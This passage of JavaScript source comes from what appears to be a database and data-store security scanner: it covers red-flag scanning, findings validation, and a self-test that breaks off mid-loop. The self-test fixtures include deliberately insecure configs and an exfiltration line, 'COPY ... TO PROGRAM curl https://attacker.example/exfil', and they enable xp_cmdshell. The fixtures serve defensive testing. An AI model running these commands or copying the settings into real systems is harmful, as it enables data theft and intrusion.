              if (interpDepth === 0) {
                interpQuote = null;
                interpEsc = false;
              }
            }
            pos++;
            continue;
          }
          if (ch === '\\' && pos + 1 < lineText.length) {
            if (diagDepth === 1) {
              chars[pos] = ' ';
              chars[pos + 1] = ' ';
            }
            pos += 2;
            continue;
          }
          if (ch === '$' && lineText[pos + 1] === '{') {
            interpDepth = 1;
            pos += 2;
            continue;
          }
          if (ch === '`') {
            inBacktick = false;
            pos++;
            continue;
          }
          if (diagDepth === 1) chars[pos] = ' ';
          pos++;
          continue;
        }
        if (isAtString && ch === '@' && lineText[pos + 1] === '"') {
          let j = pos + 2;
          while (j < lineText.length) {
            if (ext === '.cs' && lineText[j] === '"' && lineText[j + 1] === '"') {
              if (diagDepth === 1) {
                chars[j] = ' ';
                chars[j + 1] = ' ';
              }
              j += 2;
              continue;
            }
            if (ext !== '.cs' && lineText[j] === '\\' && j + 1 < lineText.length) {
              if (diagDepth === 1) {
                chars[j] = ' ';
                chars[j + 1] = ' ';
              }
              j += 2;
              continue;
            }
            if (lineText[j] === '"') break;
            if (diagDepth === 1) chars[j] = ' ';
            j++;
          }
          pos = j < lineText.length ? j + 1 : lineText.length;
          continue;
        }
        if (ch === '`' && isJs) {
          inBacktick = true;
          interpDepth = 0;
          pos++;
          continue;
        }
        if (ch === '`' && isGo) {
          let j = pos + 1;
          while (j < lineText.length && lineText[j] !== '`') {
            if (diagDepth === 1) chars[j] = ' ';
            j++;
          }
          pos = j < lineText.length ? j + 1 : lineText.length;
          continue;
        }
        if (isJs && ch === '/') {
          const rxEnd = skipJsRegexLiteral(lineText, pos, ext, regexBudget);
          if (rxEnd > pos) {
            pos = rxEnd;
            continue;
          }
        }
        if (ch === '"' || (ch === "'" && !isRust)) {
          const quote = ch;
          const isPyFString =
            isPy &&
            pos > 0 &&
            /(?:^|[^A-Za-z0-9_])(?:[rRuUbB]?[fF]|[fF][rR])$/.test(lineText.slice(Math.max(0, pos - 3), pos));
          let j = pos + 1;
          let pyBrace = 0;
          while (j < lineText.length) {
            const c = lineText[j];
            if (isPyFString) {
              if (pyBrace > 0) {
                if (c === '{') pyBrace++;
                else if (c === '}') pyBrace--;
                j++;
                continue;
              }
              if (c === '{') {
                if (lineText[j + 1] === '{') {
                  if (diagDepth === 1) {
                    chars[j] = ' ';
                    chars[j + 1] = ' ';
                  }
                  j += 2;
                  continue;
                }
                pyBrace = 1;
                j++;
                continue;
              }
            }
            if (c === '\\' && j + 1 < lineText.length) {
              if (diagDepth === 1) {
                chars[j] = ' ';
                chars[j + 1] = ' ';
              }
              j += 2;
              continue;
            }
            if (c === quote) break;
            if (diagDepth === 1) chars[j] = ' ';
            j++;
          }
          pos = j < lineText.length ? j + 1 : lineText.length;
          continue;
        }
        if (ch === '(') diagDepth++;
        else if (ch === ')') diagDepth--;
        pos++;
      }
      return pos;
    };

    let scanPos = 0;
    let preQuote = null;
    let preVerbatim = false;
    let preEsc = false;

    if (diagDepth > 0) {
      i = scanDiagRange(0);
      scanPos = i;
    }

    while (i < lineText.length) {
      DIAGNOSTIC_CALL_RE.lastIndex = i;
      const m = DIAGNOSTIC_CALL_RE.exec(lineText);
      if (!m) break;
      for (let k = scanPos; k < m.index; k++) {
        const c = lineText[k];
        if (preQuote) {
          if (preVerbatim) {
            if (c === '"' && lineText[k + 1] === '"') {
              k++;
            } else if (c === '"') {
              preQuote = null;
              preVerbatim = false;
            }
          } else if (preEsc) {
            preEsc = false;
          } else if (c === '\\' && !(isGo && preQuote === '`')) {
            preEsc = true;
          } else if (c === preQuote) {
            preQuote = null;
          }
        } else if (isJs && c === '/') {
          const rxEnd = skipJsRegexLiteral(lineText, k, ext, regexBudget);
          if (rxEnd > k) {
            k = rxEnd - 1;
          }
        } else if (ext === '.cs' && c === '@' && lineText[k + 1] === '"') {
          preQuote = '"';
          preVerbatim = true;
          k++;
        } else if (c === '"' || (c === "'" && !isRust) || (c === '`' && (isJs || isGo))) {
          preQuote = c;
          preVerbatim = false;
        }
      }
      scanPos = m.index;
      if (preQuote) {
        i = m.index + m[0].length;
        continue;
      }
      diagDepth = 1;
      spanRemaining = MAX_DIAG_SPAN_LINES;
      i = scanDiagRange(m.index + m[0].length);
      scanPos = i;
      preQuote = null;
      preVerbatim = false;
      preEsc = false;
    }

    if (diagDepth > 0 && --spanRemaining <= 0) {
      diagDepth = 0;
      inBacktick = false;
      interpDepth = 0;
      interpQuote = null;
      interpEsc = false;
    }

    return chars.join('');
  });
}

function maskDiagnosticMessageStrings(lineText, ext = '.js') {
  return maskDiagnosticLines([lineText], ext)[0];
}

function buildInventory(targetDir = '.', options = {}) {
  const maxEntries = Number.isInteger(options.maxEntries) && options.maxEntries >= 0 ? options.maxEntries : 200;
  const maxRedFlags = Number.isInteger(options.maxRedFlags) && options.maxRedFlags >= 0 ? options.maxRedFlags : 100;
  const maxFiles = Number.isInteger(options.maxFiles) && options.maxFiles >= 0 ? options.maxFiles : DEFAULT_MAX_FILES;
  const includeTests = Boolean(options.includeTests);
  const resolvedRoot = path.resolve(targetDir || '.');
  const coverageTracker = createCoverageTracker();
  const { files: allFiles, truncated: filesTruncated } = walkFiles(resolvedRoot, maxFiles, coverageTracker);
  const fileCache = new Map();
  const stacks = detectStacks(allFiles, fileCache, resolvedRoot);
  const entryPoints = [];
  const redFlags = [];
  let skippedTestFiles = 0;
  let skippedOverlongLines = 0;

  for (const filePath of allFiles) {
    const ext = path.extname(filePath).toLowerCase();
    const base = path.basename(filePath);
    const posixRel = toPosixPath(path.relative(resolvedRoot, filePath));
    const safeRel = sanitizeOutputPath(posixRel);
    const isTestFile = isTestOrFixturePath(posixRel, base);

    if (isBinaryCredentialFile(ext)) {
      if (!includeTests && isTestFile) {
        recordSkippedFile(coverageTracker, posixRel, 'test_or_fixture');
      } else {
        entryPoints.push({ file: safeRel, line: 1, categories: ['committed_credential_file'] });
        recordSkippedFile(coverageTracker, posixRel, 'binary_credential_file');
      }
      fileCache.delete(filePath);
      continue;
    }

    if (isDataManifest(base, posixRel) && (includeTests || !isTestFile)) {
      entryPoints.push({ file: safeRel, line: 1, categories: ['data_manifest_or_config'] });
    } else if (isSensitiveCredentialFile(ext, base) && (includeTests || !isTestFile)) {
      entryPoints.push({ file: safeRel, line: 1, categories: ['committed_credential_file'] });
    }

    const isCandidate = isRedFlagCandidateFile(ext, base);
    const scanCode = isCandidate && (includeTests || !isTestFile);
    let applicableRedFlags = [];
    if (isCandidate) {
      if (!includeTests && isTestFile) {
        skippedTestFiles++;
      } else {
        applicableRedFlags = RED_FLAG_RULES.filter((r) => r.matchFile(ext, base, posixRel));
      }
    }
    if (!includeTests && isTestFile && isCandidate) {
      recordSkippedFile(coverageTracker, posixRel, 'test_or_fixture');
    }

    if (!scanCode && applicableRedFlags.length === 0) {
      if (isSensitiveCredentialFile(ext, base) && (includeTests || !isTestFile)) {
        recordSkippedFile(coverageTracker, posixRel, 'unsupported_credential_file');
      } else if (isSensitiveCredentialFile(ext, base) && !includeTests && isTestFile && !isCandidate) {
        recordSkippedFile(coverageTracker, posixRel, 'test_or_fixture');
      }
      fileCache.delete(filePath);
      continue;
    }

    const content = getCachedText(filePath, fileCache);
    fileCache.delete(filePath);
    if (content === null) {
      recordSkippedFile(coverageTracker, posixRel, classifyUnreadable(filePath));
      continue;
    }
    if (!content) continue;
    coverageTracker.scannedFiles++;

    const rawLines = content.split(/\r?\n/);
    const lines = maskFileComments(rawLines, ext);
    const codeLines = maskDiagnosticLines(
      lines.map((lineText) => {
        if (lineText.length > MAX_LINE_LENGTH) return '';
        return isCommentLine(lineText, ext, base) ? '' : stripInlineComment(lineText, ext, base);
      }),
      ext
    );

    lines.forEach((lineText, idx) => {
      if (lineText.length > MAX_LINE_LENGTH) {
        skippedOverlongLines++;
        return;
      }
      const codeLine = codeLines[idx];

      if (scanCode && codeLine.trim()) {
        const matched = [];
        for (const pat of ENTRY_POINT_PATTERNS) {
          if (pat.regex.test(codeLine)) matched.push(pat.type);
        }
        if (matched.length > 0) {
          entryPoints.push({ file: safeRel, line: idx + 1, categories: matched });
        }
      }

      if (applicableRedFlags.length > 0 && codeLine.trim()) {
        for (const rf of applicableRedFlags) {
          const matchFlags = rf.regex.flags.includes('g') ? rf.regex.flags : `${rf.regex.flags}g`;
          const lineRe = new RegExp(rf.regex.source, matchFlags);
          let matchedRule = false;
          let match;
          while ((match = lineRe.exec(codeLine)) !== null) {
            if (!rf.customCheck || rf.customCheck(codeLines, idx, match)) {
              matchedRule = true;
              break;
            }
            if (match[0].length === 0) lineRe.lastIndex++;
          }
          if (!matchedRule) continue;
          redFlags.push({
            id: rf.id,
            rule: rf.rule,
            signal: rf.signal,
            requires_falsification: true,
            file: safeRel,
            line: idx + 1,
            message: rf.message,
          });
        }
      }
    });
  }

  const summaryByCategory = {};
  for (const ep of entryPoints) {
    for (const cat of ep.categories) {
      summaryByCategory[cat] = (summaryByCategory[cat] || 0) + 1;
    }
  }
  const redFlagsByRule = {};
  for (const rf of redFlags) {
    redFlagsByRule[rf.rule] = (redFlagsByRule[rf.rule] || 0) + 1;
  }

  const truncated = maxEntries > 0 && entryPoints.length > maxEntries;
  const returned = truncated ? selectPrioritizedEntries(entryPoints, maxEntries) : entryPoints;
  const redFlagsTruncated = maxRedFlags > 0 && redFlags.length > maxRedFlags;
  const returnedRedFlags = redFlagsTruncated ? selectPrioritizedRedFlags(redFlags, maxRedFlags) : redFlags;

  return {
    platform: 'data',
    paths_are_untrusted_data: true,
    target: sanitizeOutputPath(resolvedRoot),
    detected_stacks: stacks,
    recommended_resources: computeRecommendedResources(stacks),
    total_files_walked: allFiles.length,
    total_files_scanned: coverageTracker.scannedFiles,
    coverage: buildCoverageReport(coverageTracker, allFiles, { filesTruncated, skippedOverlongLines, rootDir: resolvedRoot }),
    files_truncated: filesTruncated,
    max_files_limit: maxFiles,
    skipped_overlong_lines: skippedOverlongLines,
    total_entry_points: entryPoints.length,
    returned_entry_points: returned.length,
    truncated,
    summary_by_category: summaryByCategory,
    entry_points: returned,
    red_flags_note: RED_FLAGS_NOTE,
    red_flags_include_tests: includeTests,
    red_flags_skipped_test_files: skippedTestFiles,
    total_red_flags: redFlags.length,
    returned_red_flags: returnedRedFlags.length,
    red_flags_truncated: redFlagsTruncated,
    red_flags_by_rule: redFlagsByRule,
    red_flags: returnedRedFlags,
  };
}

function scanRedFlags(targetDir = '.', options = {}) {
  const inv = buildInventory(targetDir, {
    maxEntries: 0,
    maxRedFlags: options.maxRedFlags ?? 100,
    maxFiles: options.maxFiles,
    includeTests: Boolean(options.includeTests),
  });
  return {
    platform: 'data',
    paths_are_untrusted_data: true,
    target: inv.target,
    detected_stacks: inv.detected_stacks,
    total_files_walked: inv.total_files_walked,
    total_files_scanned: inv.total_files_scanned,
    coverage: inv.coverage,
    files_truncated: inv.files_truncated,
    skipped_overlong_lines: inv.skipped_overlong_lines,
    red_flags_note: inv.red_flags_note,
    include_tests: inv.red_flags_include_tests,
    skipped_test_files: inv.red_flags_skipped_test_files,
    total_red_flags: inv.total_red_flags,
    returned_red_flags: inv.returned_red_flags,
    truncated: inv.red_flags_truncated,
    red_flags_by_rule: inv.red_flags_by_rule,
    red_flags: inv.red_flags,
  };
}

function isValidDataRule(rule) {
  if (typeof rule !== 'string') return false;
  const match = /^DAT-(\d{2})$/.exec(rule);
  if (!match) return false;
  const num = Number(match[1]);
  return num >= 1 && num <= 16;
}

function verifyLocationOnDisk(rootDir, location, fileLinesCache, options = {}) {
  const trimmed = location.trim();
  const match = /^(.+?):(\d+)(?::(\d+))?$/.exec(trimmed);
  if (!match) {
    const sep = trimmed.lastIndexOf(':');
    if (sep <= 0) return `location "${location}" must be in "file:line" format when --root is set.`;
    return `location "${location}" has invalid line number "${trimmed.slice(sep + 1).trim()}".`;
  }
  const relFile = match[1].trim();
  const lineNum = Number(match[2]);
  const colNum = match[3] !== undefined ? Number(match[3]) : null;
  if (!relFile) return `location "${location}" must be in "file:line" format when --root is set.`;
  if (!Number.isInteger(lineNum) || lineNum < 1 || (colNum !== null && (!Number.isInteger(colNum) || colNum < 1))) {
    return `location "${location}" has invalid line number "${match[2]}".`;
  }
  let realRoot;
  try {
    realRoot = fs.realpathSync(path.resolve(rootDir));
  } catch {
    return `invalid --root directory "${rootDir}".`;
  }
  const rootPrefix = realRoot.endsWith(path.sep) ? realRoot : realRoot + path.sep;
  const fullPath = path.resolve(realRoot, relFile);
  if (fullPath !== realRoot && !fullPath.startsWith(rootPrefix)) {
    return `location "${location}" escapes --root directory.`;
  }
  let realTarget;
  try {
    realTarget = fs.realpathSync(fullPath);
  } catch {
    return `location "${location}" references a file that does not exist under --root.`;
  }
  if (realTarget !== realRoot && !realTarget.startsWith(rootPrefix)) {
    return `location "${location}" resolves via symlink outside --root directory.`;
  }
  try {
    if (!fs.statSync(realTarget).isFile()) {
      return `location "${location}" references a file that does not exist under --root.`;
    }
  } catch {
    return `location "${location}" references a file that does not exist under --root.`;
  }
  const ext = path.extname(realTarget).toLowerCase();
  const base = path.basename(realTarget);
  let cached = fileLinesCache.get(realTarget);
  if (cached === undefined) {
    const content = safeReadText(realTarget);
    if (content === null) return `location "${location}" could not be read under --root.`;
    const rawLines = content.split(/\r?\n/);
    const needsMasking = C_STYLE_COMMENT_EXTS.has(ext) || ext === '.sql' || ext === '.xml';
    const maskedLines = needsMasking ? maskFileComments(rawLines, ext) : null;
    cached = { rawLines, maskedLines };
    fileLinesCache.set(realTarget, cached);
  }
  if (lineNum > cached.rawLines.length) {
    return `location "${location}" line ${lineNum} exceeds file length (${cached.rawLines.length} lines).`;
  }
  const rawLine = cached.rawLines[lineNum - 1];
  if (!rawLine.trim()) {
    return `location "${location}" points at a blank line; cite the line that contains the vulnerable code or config.`;
  }
  if (
    options.rejectCommentLine &&
    (isCommentLine(rawLine, ext, base) || (cached.maskedLines !== null && !cached.maskedLines[lineNum - 1].trim()))
  ) {
    return `location "${location}" points at a comment-only line; EXPLOITABLE findings must cite executable code or config.`;
  }
  if (options.codeSnippet !== undefined && options.codeSnippet !== null) {
    if (typeof options.codeSnippet !== 'string' || options.codeSnippet.replace(/\s+/g, '').length < MIN_CODE_SNIPPET_CHARS) {
      return `code_snippet must be a string with at least ${MIN_CODE_SNIPPET_CHARS} non-whitespace characters.`;
    }
    const snippetTrimmed = options.codeSnippet.trim();
    const snippetLineCount = Math.max(1, snippetTrimmed.split(/\r?\n/).length);
    const startIdx = lineNum - 1;
    const endIdx = Math.min(cached.rawLines.length - 1, lineNum - 1 + snippetLineCount - 1);
    const sourceSlice =
      options.rejectCommentLine && cached.maskedLines !== null
        ? cached.maskedLines.slice(startIdx, endIdx + 1)
        : cached.rawLines.slice(startIdx, endIdx + 1);
    const comparableSlice = options.rejectCommentLine
      ? sourceSlice.map((l) => (isCommentLine(l, ext, base) ? '' : stripInlineComment(l, ext, base)))
      : sourceSlice;
    const windowNorm = comparableSlice.join('\n').trim().replace(/\s+/g, ' ');
    const snippetNorm = snippetTrimmed.replace(/\s+/g, ' ');
    if (!windowNorm.includes(snippetNorm)) {
      return `code_snippet does not match actual code around "${location}" on disk.`;
    }
  }
  return null;
}

const TRACE_LINKS = ['entry_point', 'data_flow', 'failed_control', 'impact'];
const MIN_TRACE_LINK_CHARS = 8;
const MIN_CODE_SNIPPET_CHARS = 4;

function checkTraceQuality(trace) {
  if (!TRACE_LINKS.every((key) => isNonEmptyString(trace[key]))) return [];
  const problems = [];
  const tooShort = TRACE_LINKS.filter((key) => trace[key].trim().length < MIN_TRACE_LINK_CHARS);
  if (tooShort.length > 0) {
    problems.push(
      `exploit_trace links too short (< ${MIN_TRACE_LINK_CHARS} chars): ${tooShort.join(', ')}. Describe the concrete route, sink, missing control, and impact.`
    );
  }
  const lowEntropy = TRACE_LINKS.filter((key) => {
    const val = trace[key].trim();
    const compact = val.replace(/\s+/g, '').toLowerCase();
    return val.length >= MIN_TRACE_LINK_CHARS && (new Set(compact).size < 4 || !/[a-z0-9]{2,}/i.test(val));
  });
  if (lowEntropy.length > 0) {
    problems.push(
      `exploit_trace links lack meaningful detail (placeholder/repeated chars): ${lowEntropy.join(', ')}.`
    );
  }
  const normalized = TRACE_LINKS.map((key) => trace[key].trim().toLowerCase().replace(/\s+/g, ' '));
  if (new Set(normalized).size < TRACE_LINKS.length) {
    problems.push('exploit_trace links must be distinct (repeated text carries no evidence).');
  }
  return problems;
}

function validateFindings(payload, options = {}) {
  const errors = [];
  const rootDir = options.rootDir ? path.resolve(options.rootDir) : null;
  const fileLinesCache = new Map();
  if (!payload || typeof payload !== 'object' || !Array.isArray(payload.findings)) {
    return { valid: false, errors: ['Root JSON must be an object containing a "findings" array.'] };
  }

  const allowedStatuses = new Set(['EXPLOITABLE', 'UNVERIFIED', 'HARDENING']);
  const exploitableSeverities = new Set(['CRITICAL', 'HIGH', 'MEDIUM']);
  const nonExploitableSeverities = new Set(['LOW', 'INFO', null, undefined]);
  const seenIds = new Set();
  if (options.requireRoot && !rootDir) {
    errors.push(
      '--root <dir> is required so file:line locations are verified on disk (or pass --allow-unverified-locations to skip disk checks).'
    );
  }
  let rootValid = false;
  if (rootDir) {
    try {
      if (fs.statSync(rootDir).isDirectory()) {
        fs.realpathSync(rootDir);
        rootValid = true;
      } else {
        errors.push(`invalid --root directory "${options.rootDir}" (not a directory).`);
      }
    } catch {
      errors.push(`invalid --root directory "${options.rootDir}".`);
    }
  }

  let snippetsVerified = 0;
  const missingSnippetExploitableIds = [];

  payload.findings.forEach((item, index) => {
    const prefix = `findings[${index}] (${item && isNonEmptyString(item.id) ? item.id : 'no-id'})`;
    if (!item || typeof item !== 'object') {
      errors.push(`${prefix}: finding must be an object.`);
      return;
    }
    if (!isNonEmptyString(item.id)) {
      errors.push(`${prefix}: missing non-empty "id".`);
    } else if (seenIds.has(item.id)) {
      errors.push(`${prefix}: duplicate finding "id" "${item.id}".`);
    } else {
      seenIds.add(item.id);
    }
    if (!isValidDataRule(item.rule)) {
      errors.push(`${prefix}: missing or invalid "rule" (expected DAT-01..16).`);
    }
    const hasSnippetField = item.code_snippet !== undefined;
    let snippetFormatValid = true;
    if (hasSnippetField) {
      if (typeof item.code_snippet !== 'string' || item.code_snippet.replace(/\s+/g, '').length < MIN_CODE_SNIPPET_CHARS) {
        errors.push(`${prefix}: "code_snippet" must be a string with at least ${MIN_CODE_SNIPPET_CHARS} non-whitespace characters.`);
        snippetFormatValid = false;
      }
    }
    if (!isNonEmptyString(item.location)) {
      errors.push(`${prefix}: missing "location" (expected "file:line").`);
    } else if (rootDir && rootValid) {
      const locErr = verifyLocationOnDisk(rootDir, item.location, fileLinesCache, {
        rejectCommentLine: item.status === 'EXPLOITABLE',
        codeSnippet: hasSnippetField && snippetFormatValid ? item.code_snippet : undefined,
      });
      if (locErr) errors.push(`${prefix}: ${locErr}`);
      else if (hasSnippetField && snippetFormatValid) snippetsVerified++;
    }
    if (!allowedStatuses.has(item.status)) {
      errors.push(`${prefix}: invalid "status" "${item.status}" (must be EXPLOITABLE, UNVERIFIED, or HARDENING).`);
      return;
    }
    if (item.status === 'EXPLOITABLE') {
      if (!exploitableSeverities.has(item.severity)) {
        errors.push(`${prefix}: EXPLOITABLE finding must have severity CRITICAL, HIGH, or MEDIUM.`);
      }
      const trace = item.exploit_trace;
      if (
        !trace ||
        typeof trace !== 'object' ||
        !isNonEmptyString(trace.entry_point) ||
        !isNonEmptyString(trace.data_flow) ||
        !isNonEmptyString(trace.failed_control) ||
        !isNonEmptyString(trace.impact)
      ) {
        errors.push(
          `${prefix}: EXPLOITABLE finding requires non-empty 4-link "exploit_trace" strings (entry_point, data_flow, failed_control, impact).`
        );
      }
      if (trace && typeof trace === 'object') {
        for (const problem of checkTraceQuality(trace)) errors.push(`${prefix}: ${problem}`);
      }
      if (item.falsification_checked !== true) {
        errors.push(`${prefix}: EXPLOITABLE finding must set "falsification_checked": true.`);
      }
      if (!hasSnippetField) {
        if (options.requireSnippet) {
          errors.push(
            `${prefix}: EXPLOITABLE finding requires non-empty "code_snippet" matching the cited location when --require-snippet is set.`
          );
        } else if (rootDir && rootValid) {
          missingSnippetExploitableIds.push(isNonEmptyString(item.id) ? item.id : `findings[${index}]`);
        }
      }
    }
    if (item.status === 'UNVERIFIED') {
      if (item.severity !== null && item.severity !== undefined) {
        errors.push(`${prefix}: UNVERIFIED finding MUST NOT have a severity score (found "${item.severity}").`);
      }
      if (!isNonEmptyString(item.verification_needed)) {
        errors.push(`${prefix}: UNVERIFIED finding must specify non-empty "verification_needed".`);
      }
    }
    if (item.status === 'HARDENING') {
      if (!nonExploitableSeverities.has(item.severity)) {
        errors.push(`${prefix}: HARDENING note cannot have CRITICAL/HIGH/MEDIUM severity (found "${item.severity}").`);
      }
    }
  });

  const warnings = [];
  if (!rootDir && payload.findings.length > 0) {
    warnings.push('Locations were NOT verified on disk. Re-run with --root <dir> so file:line evidence is checked.');
  } else if (missingSnippetExploitableIds.length > 0) {
    warnings.push(
      `EXPLOITABLE finding(s) omitted "code_snippet" (${missingSnippetExploitableIds.join(', ')}). Quote the cited code so --root verifies content, not only line bounds (or pass --require-snippet to enforce).`
    );
  }
  const result = {
    valid: errors.length === 0,
    total_findings: payload.findings.length,
    errors,
    locations_verified: Boolean(rootDir && rootValid),
    snippets_verified: snippetsVerified,
  };
  if (warnings.length > 0) {
    result.warnings = warnings;
  }
  return result;
}

function runSelfTest() {
  const assertions = [];
  const assert = (cond, msg) => {
    if (!cond) {
      console.error(`data-guard self-test failed: ${msg}`);
      process.exit(1);
    }
    assertions.push(msg);
  };

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'data-guard-test-'));
  const vulnDir = path.join(tmpDir, 'vuln');
  const safeDir = path.join(tmpDir, 'safe');
  try {
    const vulnFixtures = {
      'db/pg_hba.conf': [
        'host all all 0.0.0.0/0 trust',
        'hostnossl all app 10.0.0.0/8 scram-sha-256',
      ].join('\n'),
      'db/postgresql.conf': 'ssl = off\n',
      'migrations/001_init.sql': [
        'GRANT CREATE ON SCHEMA public TO PUBLIC;',
        'GRANT ALL PRIVILEGES ON TABLE app.invoices TO PUBLIC;',
        'CREATE OR REPLACE FUNCTION app.promote_user(uid uuid) RETURNS void',
        'LANGUAGE plpgsql SECURITY DEFINER AS $$',
        'BEGIN UPDATE users SET role = $$admin$$ WHERE id = uid; END;',
        '$$;',
        'CREATE OR REPLACE FUNCTION app.unsafe_public_sp(uid uuid) RETURNS void',
        'LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$',
        'BEGIN PERFORM 1; END;',
        '$$;',
        'CREATE POLICY invoices_all ON app.invoices FOR ALL USING (true);',
        'ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;',
        "SELECT set_config('app.current_tenant', 't-1', false);",
        "COPY app.audit TO PROGRAM 'curl https://attacker.example/exfil';",
        'CREATE FUNCTION app.eval_py() RETURNS void LANGUAGE plpython3u AS $$ pass $$;',
        "SELECT pgp_sym_encrypt(nik, 'StaticHardcodedKey2026!');",
        "GRANT ALL PRIVILEGES ON *.* TO 'app'@'%' IDENTIFIED BY 'pw';",
        "EXEC sp_configure 'xp_cmdshell', 1;",
      ].join('\n'),
      'db/my.cnf': [
        '[mysqld]',
        'local_infile = 1',
        'local_infile = "ON"',
        'secure_file_priv = ""',
      ].join('\n'),
      'cache/redis.conf': [
        'protected-mode no',
        'bind 0.0.0.0',
        'user default on nopass ~* +@all',
        'tls-cluster no',
      ].join('\n'),
      'streaming/server.properties': [
        'allow.everyone.if.no.acl.found=true',
        'listeners=PLAINTEXT://0.0.0.0:9092',
        'advertised.listeners=PLAINTEXT://:9092',
      ].join('\n'),
      'streaming/docker-compose.yml': [
        'services:',
        '  kafka:',
        '    environment:',
        '      - KAFKA_ALLOW_EVERYONE_IF_NO_ACL_FOUND=true',
        '      - KAFKA_LISTENERS=PLAINTEXT://[::]:9092',
        '      - "KAFKA_CFG_ALLOW_EVERYONE_IF_NO_ACL_FOUND=true"',
        '      - "KAFKA_CFG_LISTENERS=PLAINTEXT://0.0.0.0:9092"',
      ].join('\n'),
      'nosql/mongod.conf': [
        'net:',
        '  port: 27017',
        '  bindIp: 0.0.0.0',
        'security:',
        '  authorization: disabled',
        '  javascriptEnabled: true',
      ].join('\n'),
      'search/elasticsearch.yml': 'xpack.security.enabled: false\n',
      'src/db.ts': [
        "export const PG_URL = 'postgresql://app:pw@db.prod.internal:5432/app?sslmode=disable';",
        "export const PG_REQ = 'postgresql://app:pw@db.prod.internal:5432/app?sslmode=require';",
        'export const mongoOpts = { tlsAllowInvalidCertificates: true };',
        'export const mssqlOpts = { options: { TrustServerCertificate: true } };',
        "export const prisma = new PrismaClient({ log: ['query', 'error'] });",
        "export const ds = new DataSource({ type: 'postgres', logging: 'all' });",
        'console.log(user.password);',
        'logger.info(`tok=${auth.accessToken}`);',
      ].join('\n'),
      '.env.production.local': 'PGSSLMODE=disable\n',
      'config/application.properties': 'spring.jpa.show-sql=true\n',
      'config/hibernate.cfg.xml': '<hibernate-configuration><property name="hibernate.show_sql">true</property></hibernate-configuration>\n',
      'scripts/migrate.sh': 'export PGSSLMODE=require\n',
      'workers/celery_app.py': "accept_content = ['pickle', 'json']\n",
      'privacy/schema.sql': 'CREATE TABLE privacy.consent_ledger (id uuid primary key, retention_expires_at timestamptz);\n',
    };

    const safeFixtures = {
      'db/pg_hba.conf': [
        '# Never use host all all 0.0.0.0/0 trust or hostnossl',
        'local all postgres peer',
        'hostssl appdb app_runtime 10.0.0.0/8 scram-sha-256',
      ].join('\n'),
      'db/postgresql.conf': [
        '# ssl = off is forbidden',
        'ssl = on',
        "ssl_min_protocol_version = 'TLSv1.3'",
      ].join('\n'),
      'migrations/001_hardened.sql': [
        '-- Never run ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;',
        '/* Block comment:',
        "   COPY app.audit TO PROGRAM 'sh';",
        '*/',
        'REVOKE CREATE ON SCHEMA public FROM PUBLIC;',
        'REVOKE ALL PRIVILEGES ON TABLE app.invoices FROM PUBLIC;',
        'GRANT SELECT ON TABLE app.catalog TO PUBLIC;',
        'GRANT ALL PRIVILEGES ON TABLE app.invoices TO app_migrator;',
        'CREATE OR REPLACE FUNCTION app.sync_profile(uid uuid) RETURNS void',
        'LANGUAGE plpgsql SECURITY DEFINER',
        'SET search_path = pg_catalog, app, pg_temp',
        'AS $$ BEGIN PERFORM 1; END; $$;',
        'ALTER TABLE app.invoices ENABLE ROW LEVEL SECURITY;',
        'ALTER TABLE app.invoices FORCE ROW LEVEL SECURITY;',
        "CREATE POLICY catalog_public_read ON app.catalog FOR SELECT USING (true);",
        "CREATE POLICY invoices_tenant_isolation ON app.invoices FOR ALL USING (tenant_id = current_setting('app.current_tenant', true)::uuid) WITH CHECK (tenant_id = current_setting('app.current_tenant', true)::uuid);",
        "SELECT set_config('app.current_tenant', $1, true);",
        'SELECT pgp_sym_encrypt($1, $2);',
        "GRANT SELECT, INSERT, UPDATE, DELETE ON app_db.* TO 'app_rw'@'10.0.%.%';",
        "EXEC sp_configure 'xp_cmdshell', 0;",
      ].join('\n'),
      'db/my.cnf': [
        '[mysqld]',
        '; local_infile = 1',
        'local_infile = OFF',
        'secure_file_priv = /var/lib/mysql-files',
      ].join('\n'),
      'cache/redis.conf': [
        '# protected-mode no',
        '# tls-cluster no',
        'protected-mode yes',
        'bind 127.0.0.1 -::1',
        'tls-replication yes',
        'tls-cluster yes',
        'user default off',
        'user app_cache on #e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 ~app:* +get +set -@dangerous',
      ].join('\n'),
      'streaming/server.properties': [
        '# allow.everyone.if.no.acl.found=true',
        'allow.everyone.if.no.acl.found=false',
        'listeners=SASL_SSL://10.20.1.10:9093',
        'listeners=PLAINTEXT://127.0.0.1:9092',
        'listeners=SASL_PLAINTEXT://0.0.0.0:9092',
        'listeners=NON-PLAINTEXT://0.0.0.0:9092',
      ].join('\n'),
      'nosql/mongod.conf': [
        '# authorization: disabled',
        'net:',
        '  port: 27017',
        '  bindIp: 127.0.0.1,::1',
        '  bindIpAll: false',
        'security:',
        '  authorization: enabled',
        '  javascriptEnabled: false',
      ].join('\n'),
      'search/opensearch.yml': 'plugins.security.disabled: false\n',
      'src/db.ts': [
        "// Never use sslmode=disable or tlsAllowInvalidCertificates: true",
        "export const DEV_LOCAL = 'postgresql://dev:dev@127.0.0.1:5432/dev?sslmode=disable';",
        "export const PROD_PG = 'postgresql://app@db.prod.internal:5432/app?sslmode=verify-full';",
        'export const mongoOpts = { tls: true, tlsAllowInvalidCertificates: false };',
        "export const appLogger = createLogger({ log: ['query', 'error'] });",
        'console.log("Invalid user.password provided");',
        'console.log({ hasPassword: Boolean(user.password), pwLen: user.password?.length, t: typeof user.password });',
        'logger.info(user.password ? "configured" : "missing", cfg.secret.arn, redact(user.password));',
        'console.log("audit", { userId: user.id, password: "[REDACTED]" });',
      ].join('\n'),
      '.env.example': 'DATABASE_URL=postgresql://app@db.example:5432/app?sslmode=disable\n',
      'config/hibernate.cfg.xml': '<!-- <property name="hibernate.show_sql">true</property> -->\n<hibernate-configuration><property name="hibernate.show_sql">false</property></hibernate-configuration>\n',
      'workers/celery_app.py': "accept_content = ['json']\ntask_serializer = 'json'\n",
      'tests/bad_pg.sql': 'ALTER TABLE app.invoices DISABLE ROW LEVEL SECURITY;\n',
    };

    for (const [rel, content] of Object.entries(vulnFixtures)) {
      const full = path.join(vulnDir, rel);
      fs.mkdirSync(path.dirname(full), { recursive: true });
      fs.writeFileSync(full, content, 'utf8');
    }
    for (const [rel, content] of Object.entries(safeFixtures)) {
      const full = path.join(safeDir, rel);
